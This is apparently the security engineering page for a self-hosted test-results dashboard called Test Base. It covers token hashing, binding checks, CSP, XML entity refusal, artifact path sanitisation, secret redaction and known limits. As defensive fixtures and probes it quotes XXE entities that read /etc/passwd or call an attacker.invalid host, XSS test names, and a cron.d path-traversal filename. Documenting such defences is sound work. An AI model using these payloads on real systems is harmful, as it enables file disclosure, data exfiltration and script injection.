# Security

[SECURITY.md](../SECURITY.md) is the policy: how to report something, what is in
scope, what to expect. This page is the engineering companion — where each
control actually lives, how to verify it on your own instance in one command,
and, in the last section, what Test Base deliberately does **not** protect against
in this release. That last section is the one worth reading before you deploy.

Everything shown below was run against Test Base 0.1.0.

## The shape of the problem

Two facts drive every decision here.

**Test Base's primary input is untrusted text that it renders in a browser.** A
failure message is whatever the test printed: an assertion diff, an HTTP response
body, a stack trace, a fragment of HTML the code under test produced, the
connection string it failed to connect with. It arrives from CI, from
repositories nobody on the Test Base side reviews, and it is stored, indexed,
shown to humans and written into exported HTML files that get attached to
tickets.

**The default deployment is unauthenticated and bound to loopback, and that
pairing is load-bearing.** Test Base does not have a mode where it listens on a
network with no authentication unless a human typed a flag that says so.

## Binding

<a id="binding"></a>

`Settings.check_bind_safety()` in `src/test_base/config.py` is the single gate,
called by `serve` before the socket is opened and again in the app's lifespan.
It refuses rather than warns:

```shell
$ test-base serve --host 0.0.0.0 --port 8199
error: refusing to bind 0.0.0.0:8199 with no authentication. Create a token with
`test-base token create`, set TEST_BASE_API_TOKEN_HASHES, or pass
--insecure-no-auth if this really is a throwaway development host.
  host: 0.0.0.0
  port: 8199
$ echo $?
78
```

78 is `EX_CONFIG`, so a supervisor can tell a misconfiguration apart from a
crash and stop restarting it.

Loopback detection is `ipaddress.ip_address(host).is_loopback` plus the literals
`localhost` and `::1` — the whole `127.0.0.0/8` range, not just `127.0.0.1`.

The opt-out is loud, on every start, in two places:

```shell
$ test-base serve --host 0.0.0.0 --port 8199 --insecure-no-auth
01:38:40 WARNING test_base.cli.commands.serve  AUTHENTICATION IS DISABLED and Test Base is
    bound to 0.0.0.0:8199. Anyone who can reach this port can read and write every test result.
  auth      DISABLED on a public interface
01:38:40 WARNING test_base.api.app             AUTHENTICATION IS DISABLED and Test Base is
    bound to 0.0.0.0:8199. …
```

Configuring any token flips `auth_enabled` on by itself
(`Settings._auth_follows_exposure`), so the failure mode of "I set a token and
forgot to enable auth" does not exist.

`check_bind_safety()` also warns — without refusing — when
`cors_allow_origins` contains `*`, because any website a user visits could then
read this API from their browser.

## Tokens

`src/test_base/credentials.py`. Only hashes are stored:
`pbkdf2_sha256$<iterations>$<salt-hex>$<hash-hex>`, 120 000 iterations of
PBKDF2-HMAC-SHA256 with a 16-byte salt, compared with `hmac.compare_digest`.

A KDF rather than a bare SHA-256 is a deliberate choice for a specific mistake:
the tokens Test Base generates carry 256 bits of entropy and a plain digest would
be fine for them, but nothing stops an operator setting
`TEST_BASE_API_TOKENS=letmein`. PBKDF2 makes that expensive to exploit instead of
free. To keep 120 000 iterations off the request path, a successful verification
is memoized for the life of the process on a SHA-256 fingerprint of the presented
token, so the KDF runs once per distinct token rather than once per request; the
rejection set is capped at 4096 entries so a flood of bad tokens cannot grow the
process without limit.

```shell
$ test-base token create --label ci

  Token (shown once — copy it now)
  ths_930NYCSZN-jva--X3gJWFk2Sst-esPPNs7O8rsmQ-P4

  Configure the server with the hash, not the token:
  export TEST_BASE_API_TOKEN_HASHES="pbkdf2_sha256$120000$a98cad7071abf1fd43739cf0827bbb8a$74872c1d8e0b249632f78199d9a9d23900e03ae7bbe16775585101177d96d214"
```

The `ths_` prefix costs four characters and buys recognition by a secret scanner
and by a human reading a log.

**A token is never accepted as a command-line argument.** There is no `--token`
flag anywhere; `test-base publish` takes `--token-env` or `--token-file`, and
`test-base token hash` reads from the environment. argv is world-readable in `ps`
to every user on the machine, lands in shell history, and CI systems routinely
echo the command they are about to run.

Both header forms are the same token and the same check:

```shell
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST $BASE/api/v1/imports \
    -H "Authorization: Bearer $TOK" -F file=@results.xml -F project=p
201
$ curl -s -o /dev/null -w '%{http_code}\n' -X POST $BASE/api/v1/imports \
    -H "X-API-Key: $TOK" -F file=@results.xml -F project=p
201
$ curl -s -X POST $BASE/api/v1/imports -F file=@results.xml -F project=p
{"error":"unauthorized","message":"a valid bearer token is required; send it as `Authorization: Bearer <token>` or `X-API-Key: <token>`"}
```

`X-API-Key` exists because several CI systems make it awkward to set an
`Authorization` header on a generic HTTP step. It is not a weaker credential —
but note that a header named `X-API-Key` is more likely to be logged verbatim by
an intermediary than `Authorization`, which most proxies and log pipelines
already know to redact. Prefer `Bearer` where you have the choice.

A missing, malformed and wrong token all produce the same 401 and the same
message. Which of the three it was is free information for an attacker.

Rotation is additive: `TEST_BASE_API_TOKEN_HASHES` is a list, so add the new hash,
roll the publishers, then remove the old one. No downtime, no window where both
are invalid.

### The token store

A token can also live in the database instead of the environment
([ADR-0006](adr/0006-access-identity-audit.md) D2):

```shell
$ test-base token create --name ci-payments --project 'payments-*' --expires 90d
$ test-base token list
$ test-base token revoke ci-payments
```

A stored token is `ths_<id>_<secret>`: a 12-hex-character public id the server
finds its row by, and 43 alphanumerics — 256 bits — of secret. The row holds the
same PBKDF2 hash as above, never the token. It is read on **every** request, so
revoking a token or letting it expire takes effect on the next one, with no
restart and no cache to wait out; what is memoized is only the PBKDF2 result for
a presented token. `last_used_at` is written once a minute by the server rather
than on each request, so authentication never queues behind a write.

What a stored token may do is a set of grants — a role on a project pattern —
fixed when it is issued:

| Role | Allows |
|---|---|
| `read` | Reading, when reads need a token. |
| `publish` | Imports, runs, events and artifacts — for its projects. |
| `triage` | Triage — for its projects. |
| `maintain` | Triage, and the project's quality gate. |
| `admin` | Everything, on every project: deletes, tokens, grants, the audit log. |

A token never holds both `publish` and `maintain`: the credential that posts a
project's results must not be able to lower the bar they are judged by. A token
scoped to `payments-*` that posts to `ledger-worker` gets a 403 naming the role
and the project, and the refusal lands in the [audit log](#the-audit-log).
Environment tokens keep the powers they had — a write token holds `publish` and
`triage` on everything, an admin token `admin`, which now also covers publishing
and triage — and still cannot be revoked from inside Test Base. Any token that is not an admin token turns authentication on,
wherever it is stored.

### Triage is a write, unless you open it

Recording triage on a failure group — `PATCH /api/v1/failures/{fingerprint}` —
needs `triage` on the group's project, like every other write needs its role. The
dashboard acts for a person only when one is [signed in](#people-in-the-dashboard),
and it asks `GET /api/v1/me` first, so a form the reader cannot submit says why
instead of failing on save. The people triaging, though, are usually the team
reading the dashboard, not the CI job that holds the token, and triage never
changes a result: an `ignored` failure still fails its run.
`TEST_BASE_OPEN_TRIAGE=true` hands `triage` on every project to everyone who can
read, and nothing else — imports, events, finishing a run, gates and retention
stay exactly as guarded as before.

What opening it costs: anyone who can reach the dashboard can mark any failure
group `ignored` or `fixed`, or point its issue link somewhere else. They cannot
hide a failure — counts, statuses and pass rates do not read triage — and an
issue link is accepted only as `http://` or `https://`, so it can never become a
`javascript:` URL in somebody else's browser. Every change is in the
[audit log](#the-audit-log) — as `anonymous`, from the client's address, when
triage is open to anyone; with a name when a person is
[signed in](#people-in-the-dashboard).

### Quality gates are maintain to change, and read by everyone

Changing a project's quality gate — `PUT` or `DELETE /api/v1/gates/{project_key}`
— needs `maintain` on the project, or `admin`. The publishing token is the one in
every repository's CI settings; if it could set gates, any pipeline could lower
the bar its own results are judged by — which is why no token may hold `publish`
and `maintain` together. Reading a gate, and a run's verdict, stays as open
as every other read, so a failing check can always say what it checked
([ADR-0005](adr/0005-quality-gates.md)).

### Pull request checks are posted from CI, with CI's token

`test-base gate check --github` / `--gitlab` call GitHub and GitLab from the CI
job, not from the server: the server holds no credential for either and makes no
outbound request. The tokens come from the environment — `GITHUB_TOKEN`,
`GITLAB_TOKEN`, or the variables `--github-token-env` / `--gitlab-token-env` name —
and never from a flag. Give them the least they need: on GitHub,
`permissions: statuses: write`, and `pull-requests: write` only with `--comment`;
on GitLab, a project access token with the `api` scope, in a masked variable.

A comment is Markdown, with HTML and @-mentions, and test names are written by
whoever wrote the tests. Every value from a run therefore reaches a comment only
inside a code span — where neither service renders Markdown, HTML or mentions —
with backticks fenced and pipes escaped, so a test named `@everyone` or
`[sign in](https://…)` arrives as those characters. Only commit status
descriptions, which both services show as plain text, carry run data outside a
code span. `tests/test_checks.py` holds this with a failing test whose name is
all of those at once — a mention, a link, an image tag, a backtick and a pipe.

## People in the dashboard

The dashboard can act for a person, two ways
([ADR-0006](adr/0006-access-identity-audit.md) D10). Neither is an account: Test
Base stores no passwords and speaks neither SSO nor SAML.

**A reverse proxy signs them in.** oauth2-proxy, Authelia, Cloudflare Access or
Tailscale Serve does the sign-in and names the person in a header:

```shell
TEST_BASE_IDENTITY_HEADER=X-Forwarded-Email
TEST_BASE_IDENTITY_GROUPS_HEADER=X-Forwarded-Groups   # optional
TEST_BASE_TRUSTED_PROXIES=10.0.4.0/24                  # the proxy's address or network
```

The header is believed only on a request whose immediate peer is a trusted proxy;
from anyone else it is ignored, because anyone can type a header. The same rule
governs `X-Forwarded-For`, which the audit log reads the client's address from,
and `X-Forwarded-Proto`. That is why `test-base serve` now runs Uvicorn with its
own proxy-header handling off: it would replace the peer's address with the
forwarded one before Test Base could ask whether to believe it. **Make the proxy
strip the identity header from incoming requests**, or a client could send one
through it.

What a person may do comes from grants on `user:<login>` (lower-cased) and on
each `group:<name>` the groups header lists, plus `TEST_BASE_DEFAULT_PERSON_ROLE`
(`none`, `read` or `triage`) for everyone signed in:

```shell
$ test-base access grant group:payments-qa triage --project 'payments-*'
$ test-base access grant user:alice@example.com maintain --project payments-api
```

**A personal token, exchanged for a session.** Where no such proxy exists, a
person pastes a token into Settings once. `POST /api/v1/session` answers with an
`HttpOnly`, `SameSite=Strict` cookie — `Secure` over HTTPS — naming a session the
server stores as a SHA-256 of its value. The page never holds the token, so an
XSS bug has none to steal. The session acts as the token, lasts
`TEST_BASE_SESSION_HOURS` (12), and ends the moment the token is revoked. This is
also how an administrator uses Settings on a server other machines can reach:
sign in with the admin token.

### Ambient credentials need a same-origin request

A session cookie and a proxy's header reach the server whether or not the person
meant to send them: a hostile page can make their browser post a form here, and
`POST /imports` is a multipart upload — a "simple" request that needs no CORS
preflight. So a write carried only by either must show it came from this site:
`Sec-Fetch-Site: same-origin`, or an `Origin` whose host is the request's own.
Anything else is a 403 with `detail.needed: "same-origin"`. Signing in and out
are checked the same way when a browser's headers are present. A bearer token is
not ambient — a page cannot make a browser send one — and is not checked.

## Untrusted test output in a browser

The dashboard's rule, enforced by review: **no `innerHTML` with interpolated
data.** Text goes in with `textContent`, structure with `document.createElement`.

The boundary that used to need the most care — a whole data set embedded inside a
`<script>` element in an exported file — no longer exists: the dashboard is
served as static files and fetches everything from the API
([ADR-0003](adr/0003-drop-the-offline-export.md)). There is no document into
which a test name is interpolated, so the byte sequence `</script` in a stack
trace is just text in a JSON response.

What remains is the browser-side rule, and it is enforced by test:
`tests/test_frontend_assets.py` fails the build if any file in the dashboard
assigns `innerHTML`, generates an inline event handler, or reaches for `eval`.
The fixture suite includes a test literally named
`<script>alert(1)</script>`, which renders as those characters on every page it
appears on.

The adapters carry payloads through verbatim rather than sanitizing them.
Importing `tests/fixtures/junit/html-injection.xml` stores test names that read:

```
'escapes <script>alert(1)</script> in the product title'
'escapes </script><img src=x onerror=alert(1)> in the coupon code'
'escapes "><b> in the search box'
```

That is correct. Those are legitimate names for a suite that tests output
escaping, and an adapter that mangled them would make the suite untestable. The
escaping belongs at the point of rendering, not the point of parsing.

### CSP

Sent on every response, including the static dashboard and the OpenAPI docs, by
raw-ASGI middleware in `src/test_base/api/app.py`. Verified on the wire:

```
content-security-policy: default-src 'none'; script-src 'self'; style-src 'self';
  img-src 'self' data:; font-src 'self'; connect-src 'self'; form-action 'none';
  frame-ancestors 'none'; base-uri 'none'
x-content-type-options: nosniff
x-frame-options: DENY
referrer-policy: no-referrer
cross-origin-opener-policy: same-origin
permissions-policy: camera=(), microphone=(), geolocation=(), payment=()
```

No `unsafe-inline`, no `unsafe-eval`, no remote origin. That policy is only
possible because the frontend ships no inline script, no inline style and loads
nothing from a CDN — which is the security half of ADR-0001 D7. If you ever find
yourself loosening the CSP to make a feature work, the feature is wrong.

The middleware is written as raw ASGI rather than `BaseHTTPMiddleware` because
the latter buffers responses, which would defeat the SSE endpoint entirely.

**The exported snapshot carries no CSP.** It is a single `file://` document; a
`<meta>` policy would be weaker than a header, and under `default-src 'none'`
self-defeating for a file whose script and style are inline by construction. In
the export, `embed_json` and the no-`innerHTML` rule are not defence in depth —
they are the whole defence. That is why both are enforced where the data is
written rather than where it is displayed.

## XML entity attacks

All XML parsing goes through `defusedxml.ElementTree.iterparse`. DTDs, entity
declarations and external references are refused before anything is expanded.
Two fixtures keep it that way, and both currently produce the same refusal:

```shell
$ curl -s -X POST $BASE/api/v1/imports -F file=@tests/fixtures/junit/billion-laughs.xml -F project=sec
{"error":"adapter_error","message":"this XML declares a DTD or entities and was refused before it
was expanded. Entity expansion is how an 'XML bomb' turns a 200-byte upload into gigabytes of
memory, and how an XXE reads files off the server, so Test Base never processes it. Re-export the
report without a DOCTYPE.","detail":{"reason":"DTDForbidden"}}   [422]

$ curl -s -X POST $BASE/api/v1/imports -F file=@tests/fixtures/junit/xxe.xml -F project=sec
{"error":"adapter_error","message":"this XML declares a DTD or entities …","detail":{"reason":"DTDForbidden"}}   [422]
```

`xxe.xml` contains `<!ENTITY xxe SYSTEM "file:///etc/passwd">` and
`<!ENTITY remote SYSTEM "http://attacker.invalid/collect?c=1">`, referenced from
a `<failure>` message and body. Neither is resolved: the DOCTYPE is rejected
before the document body is read at all.

Note the refusal is *categorical*. A report with a legitimate DOCTYPE — there is
no such thing in practice for JUnit XML — is also refused. Refusing a DOCTYPE is
much easier to reason about than allowing one and trying to constrain what it can
do.

**The contributor rule:** `xml.etree`, `lxml` and `minidom` must not appear in an
import statement anywhere under `src/`. There is no trusted XML input here, so
there is no exception for "internal" files.

`defusedxml` is a hard runtime dependency in `pyproject.toml`, not an extra, for
exactly this reason.

## Size and decompression limits

Every limit is enforced **while streaming**, never after buffering. Checking
`Content-Length` is advisory, and reading a file first and measuring it
afterwards is precisely the denial of service the limit exists to prevent.
`read_bounded()` in `src/test_base/service/imports.py` counts bytes as they arrive
and aborts the moment the count is exceeded; `FilesystemArtifactStore.put()` does
the same and unlinks its partial temp file on the way out.

| Setting | Default | Guards |
|---|---|---|
| `TEST_BASE_MAX_REPORT_BYTES` | 64 MiB | The uploaded report, before decompression. |
| `TEST_BASE_MAX_DECOMPRESSED_BYTES` | 512 MiB | What a compressed upload may expand to. |
| `TEST_BASE_MAX_ARTIFACT_BYTES` | 128 MiB | One attached artifact. |
| `TEST_BASE_MAX_TEXT_FIELD_BYTES` | 256 KiB | One stack trace or log body. Longer text is truncated *and the attempt is flagged*, never silently cut. |
| `TEST_BASE_MAX_EVENTS_PER_BATCH` | 5000 | One `POST /runs/{id}/events` batch. |

```shell
$ # a server started with TEST_BASE_MAX_REPORT_BYTES=2048, against a 2496-byte file
$ curl -s -X POST $BASE/api/v1/imports -F file=@tests/fixtures/junit/simple.xml -F project=p
{"error":"payload_too_large","message":"report exceeds the 2048 byte limit
(TEST_BASE_MAX_REPORT_BYTES); split the upload or raise the limit","detail":{"limit_bytes":2048}}   [413]
```

`WarningCollector` applies the same idea to the *response*: 500 warnings maximum,
then a count of what was dropped. A pathological file produces a bounded reply.

Two honest gaps. First, `max_decompressed_bytes` is defined and validated but the
built-in adapters do not decompress anything — neither accepts a `.gz` or `.zip`
upload — so the setting is a promise to a future adapter rather than an active
control today. Second, the report is read into memory (a bounded `BytesIO`)
because auto-detection needs to rewind the stream; with the default limit that is
up to 64 MiB per concurrent import, so if you raise it, raise it knowing that.

## Artifact paths

`src/test_base/storage/artifacts.py`. The only value in that module ever allowed
to become a path is a validated 64-character lowercase hex digest:

```python
_SHA256_RE = re.compile(r"^[0-9a-f]{64}$")
```

Blobs live at `<root>/<aa>/<bb>/<sha256>`. A SHA-256 hex digest cannot contain a
separator, a dot segment, a colon, a drive letter or a non-ASCII byte, so **the
name a publisher supplied never touches the filesystem**. It is a database column
and a `Content-Disposition` value, which makes it a display problem rather than a
filesystem one.

The name is still cleaned, in two layers with deliberately different behaviour:

- `service.runs.safe_artifact_name()` — a best-effort *repair*, applied on the
  upload path. Strips separators, NULs, CR/LF and quotes; replaces `..`; prefixes
  a Windows device name with `_`.
- `storage.artifacts.sanitize_artifact_name()` — a *refusal*, applied in the
  store. A separator, a `..`, a NUL or a device name is a `ValidationError`, not
  a rewrite. A store that silently turned `../../etc/passwd` into `passwd` would
  hand the next component a name its author never wrote and make the guarantee
  impossible to test.

The upload path repairs first, so the API answers 201 with a mangled name rather
than 422:

```shell
$ curl -sX POST "$BASE/api/v1/runs/$RUN/artifacts" \
    -F 'file=@shot.png;filename=../../../../etc/cron.d/evil'
stored name: '____etccron.devil'

$ curl -sX POST "$BASE/api/v1/runs/$RUN/artifacts" -F 'file=@shot.png;filename=CON.png'
stored name: '_CON.png'
```

Ugly, and safe, and it is the label only — the bytes went to
`artifacts/4a/8b/4a8bc502…`.

Downloads are always `Content-Disposition: attachment`, always the stored content
type, and always `X-Content-Type-Options: nosniff`. An artifact is
attacker-supplied content served from Test Base's own origin; rendering it inline
would hand any publisher a stored XSS on the dashboard's domain.

Blobs are content-addressed rather than run-scoped, so an unreferenced blob is
left on disk when the row that pointed at it rolls back. It is deduplicated and
harmless, and deleting it would be wrong the moment two runs share it. A prune
unlinks the blobs of the runs it deletes once nothing else references them
([ADR-0002](adr/0002-data-retention.md) D4); a blob orphaned by a rolled-back
upload is never collected.

## Secret redaction

`Redactor` in `src/test_base/logging.py`, applied on the way **in**: to log
records through a filter installed on Test Base's handler, and to the failure
text, stdout, stderr, logs and skip reason of every attempt as it is folded into
a row (`src/test_base/storage/repositories.py`, `_on_test_finished` and
`_failure_json`). Redacted-in means a secret is not in the database, not in the API
response and not in the export — not merely hidden in one view.

Each pattern must have exactly one capturing group, and only the group is
replaced, so the key stays readable:

```shell
$ # a JUnit report whose <failure> body contains real-looking credentials
$ curl -s "$BASE/api/v1/runs/$R" | jq -r '.tests[0].attempts[0].failure.stack_trace'
Request headers: Authorization: ***REDACTED*** ***REDACTED***
DSN: postgresql://app:***REDACTED***@db.internal:5432/app
config: api_key=***REDACTED***

$ curl -s "$BASE/api/v1/runs/$R" | jq -r '.tests[0].attempts[0].stdout'
AWS_ACCESS_KEY_ID=AKIA***REDACTED***
```

The defaults in `DEFAULT_REDACTION_PATTERNS` cover `Bearer` and `Basic`
credentials, PEM private-key blocks, database URLs with an inline password
(`postgres`, `postgresql`, `mysql`, `mongodb`, `redis`, `amqp`, with or without a
SQLAlchemy driver suffix such as `postgresql+psycopg://`), AWS access key
ids, GitHub `ghp_` tokens, Slack `xox*` tokens, JWTs, and a generic `key=value`
rule for `api_key`, `apikey`, `access_key`, `token`, `secret`, `password`,
`passwd`, `pwd`, `authorization`, `auth_token`, `private_key` and
`client_secret`.

Note the first line above: `Authorization: Bearer <token>` loses **both** the
token (to the `bearer` pattern) and the word `Bearer` (to the generic
`authorization:` rule that runs after it). The source comment predicts only the
first. It is more aggressive than intended and no less safe.

### Adding your own

Every organisation has one secret shape the defaults have never seen.
`TEST_BASE_REDACTION_PATTERNS` **replaces** the defaults rather than extending
them, so include the ones you still want. Both a comma-separated string and a
JSON array are accepted:

```shell
$ TEST_BASE_REDACTION_PATTERNS='(?i)\bacme_([A-Za-z0-9]+)' test-base serve
```

**The trap: a comma inside a pattern.** The comma-separated form splits on every
comma, including the one in a `{8,64}` quantifier, and the result does not
compile:

```shell
$ TEST_BASE_REDACTION_PATTERNS='(?i)tok_([A-Za-z0-9]{8,64})' python -c "from test_base.config import Settings; Settings()"
ValidationError: Value error, invalid redaction pattern '(?i)tok_([A-Za-z0-9]{8':
  missing ), unterminated subpattern at position 8
```

Use the JSON-array form for any pattern containing a comma:

```shell
$ TEST_BASE_REDACTION_PATTERNS='["(?i)tok_([A-Za-z0-9]{8,64})"]' python -c "
from test_base.config import Settings; from test_base.logging import Redactor
print(Redactor(Settings().redaction_patterns).redact('tok_ABCDEFGHIJKL rest'))"
tok_***REDACTED*** rest
```

The failure is loud — the process refuses to start — which is the right way round,
but the message names the regex rather than the comma, so it is worth knowing in
advance. A pattern with no capturing group is silently ignored by `Redactor`
rather than applied, so make sure yours has one.

`TEST_BASE_REDACTION_ENABLED=false` turns the whole thing off. There is one
legitimate reason to do that — you have an external scrubber in front — and
several bad ones.

**The honest limitation.** Redaction is regular expressions over arbitrary text.
It is a strong second line of defence and it is not a guarantee. A base64 blob
with no surrounding keyword, a secret split across two lines, a bespoke token
format — these get through. Do not treat Test Base as a place secrets cannot
reach. Treat it as a system that reduces the damage when they do, and fix the
leak at the test.

## What Test Base does not protect against

This is the most useful section on the page. None of the following is a
vulnerability; all of it is missing or limited on purpose.

**Reads are not scoped by project.** Writes are: a token, a person and a
session publish, triage and change gates only where they hold the role
([the token store](#the-token-store)). Reads are open by default, and with
`TEST_BASE_REQUIRE_AUTH_FOR_READS=true` any authenticated caller still reads every
project — read scoping means filtering every query, the facets and the live
stream, and is left until it is asked for
([ADR-0006](adr/0006-access-identity-audit.md) D9). If some results must not be
visible to some readers, run a second Test Base. `AuthorizationError` (403) is
what every refused write raises, with the role and project it needed.

**There is one workspace, and it is not a tenancy boundary.** Every row carries
`workspace_id` from the first migration — that is ADR-0001 D9, so the column
never has to be added to a populated events table later — but the OSS edition
creates exactly one workspace, derives its id from the slug, and offers no way to
create or select another. Treat the schema column as future-proofing, not as
isolation.

**What a publisher says about a run is not verified.** A run's `team`, `branch`,
`commit` and `pipeline_url` are whatever the publisher typed, and a token granted
`payments-api` can publish a green run for it that never ran. What *is* known is
which token published it: the [audit log](#the-audit-log) records that, from the
token the server checked rather than from anything in the request, and the run
page shows it as "published by".

<a id="the-audit-log"></a>
**The audit log is a record, not a vault.** Every change — runs opened, published
to and finished, imports, triage, gates, prunes, tokens, grants, sign-ins and
sign-outs — is written in the same transaction as the change, with the principal,
how it authenticated, the request id, the client's address and the user agent
([ADR-0006](adr/0006-access-identity-audit.md) D4–D6). A refusal of a known
caller is recorded too, best-effort and in a transaction of its own — the request
it records is failing — at most once a minute per caller, role and project. Reads
are not recorded, nor are unknown tokens (401s, usually scanners). Pruning runs never touches it; only
`test-base audit prune --older-than …` does, and it records itself. What it does
not do: resist someone with write access to the database, who can edit or delete
rows. It is not hash-chained, and it is not shipped anywhere — export it with
`test-base audit export` if it has to live beyond this server.

**There is no rate limiting.** No per-token quota, no per-IP throttle, no
concurrency cap on imports. A publisher in a retry loop is limited only by the
size caps and by SQLite's single-writer ceiling, which under load means everyone
else's imports queue behind it (see [Scaling](scaling.md)). If the port is
reachable by anything you do not control, put a rate limit in the proxy.

**Deleting data needs its own credential.** `POST /api/v1/retention/prune` is the
only endpoint that deletes runs, and it needs the `admin` role, which no
publishing token holds: those tokens live in repository settings, get copied
between projects and are the likeliest to leak. A credential that can post a test
result must not also be able to delete a year of them
([ADR-0002](adr/0002-data-retention.md) D8). Configure
`TEST_BASE_ADMIN_TOKEN_HASHES` with `test-base token create --admin`, or keep one
in the token store with `test-base token create --name ops --admin`.

An unauthenticated **loopback** instance is admin without a token, because anyone
who can reach that port can already run `test-base prune` in a terminal. An
instance bound to a public interface with `--insecure-no-auth` is **not** — open
writes are a choice you made knowingly, and open deletes are a second one.

Nothing ages out on a timer, so until you schedule a prune, storage still grows
monotonically. Plan a volume either way.

**No single-run deletion.** There is no `DELETE /runs/{id}`. Removing one bad
import means a cutoff that covers it, or `test-base prune` on the host.

**Nothing is encrypted at rest.** The SQLite file and the artifact tree are plain
files. `ensure_directories()` chmods the data directory to `0700` and blobs to
`0600` where the platform supports it, which stops another *unprivileged* user on
the same host — nothing more. Use an encrypted volume if the disk matters.

**Test Base speaks plain HTTP.** There is no TLS listener and no plan for one;
terminate TLS in front of it. A bearer token sent over plain HTTP across a
network is a token you have given away. The Compose file publishes to `127.0.0.1`
for exactly this reason.

**An environment token cannot be revoked from inside Test Base.** Revoking one
means editing `TEST_BASE_API_TOKEN_HASHES` and restarting. A stored token —
`test-base token create --name …` — is revoked with `test-base token revoke`,
from the next request, and can carry an expiry.

**`--insecure-no-auth` on a public interface is a deployment decision, not a
vulnerability.** It warns on every start and banners the dashboard. If you use it
anyway, anyone who can reach the port can read and write every test result.

**Anyone who can write to `TEST_BASE_DATA_DIR` or the environment already owns the
process.** Redaction patterns, token hashes and the CSP all come from
configuration; a person who can change that can turn any of them off.

## Verifying a deployment

Five commands, from a machine that is *not* the server:

```shell
# 1. Auth is on and writes are closed.
curl -s -o /dev/null -w '%{http_code}\n' -X POST https://test-base.internal/api/v1/runs \
  -H 'content-type: application/json' -d '{"project_key":"probe"}'      # expect 401

# 2. TLS terminates in front, and the security headers survive the proxy.
curl -sI https://test-base.internal/ | grep -Ei 'content-security-policy|x-frame|nosniff'

# 3. Entity expansion is refused.
printf '<?xml version="1.0"?><!DOCTYPE t [<!ENTITY x SYSTEM "file:///etc/passwd">]><testsuites/>' \
  > /tmp/xxe.xml
curl -s -X POST https://test-base.internal/api/v1/imports -H "Authorization: Bearer $TOK" \
  -F file=@/tmp/xxe.xml -F project=probe                                # expect DTDForbidden

# 4. Reads are as open or as closed as you intended.
curl -s -o /dev/null -w '%{http_code}\n' https://test-base.internal/api/v1/runs

# 5. Your own secret shapes are redacted before storage. Publish a report whose
#    failure text contains a dummy credential in your format, then read it back:
curl -s "https://test-base.internal/api/v1/runs/$RUN" | grep -c 'REDACTED'
```

If (1) returns 201, stop and read [Binding](#binding).
